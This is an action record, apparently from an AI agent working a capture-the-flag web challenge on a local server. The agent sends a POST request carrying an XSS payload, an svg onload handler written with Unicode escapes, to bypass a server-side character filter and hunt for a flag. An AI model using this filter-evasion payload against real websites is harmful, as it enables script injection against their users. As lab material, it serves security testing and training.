# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用Unicode转义\u0061等替代a/b/c字符绕过过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证JS Unicode转义payload是否绕过服务端字符过滤并在浏览器中还原执行","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=\u003csvg/onload=\\u0074\\u0068\\u0072\\u006f\\u0077('XSS')\u003e","redirect-times":3,"regexp-match":"(?i)(flag|\\{[a-z0-9_-]+\\})","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"使用Unicode转义\\u0061等替代a/b/c字符绕过过滤","identifier":"xss_unicode_escape_bypass"}
```

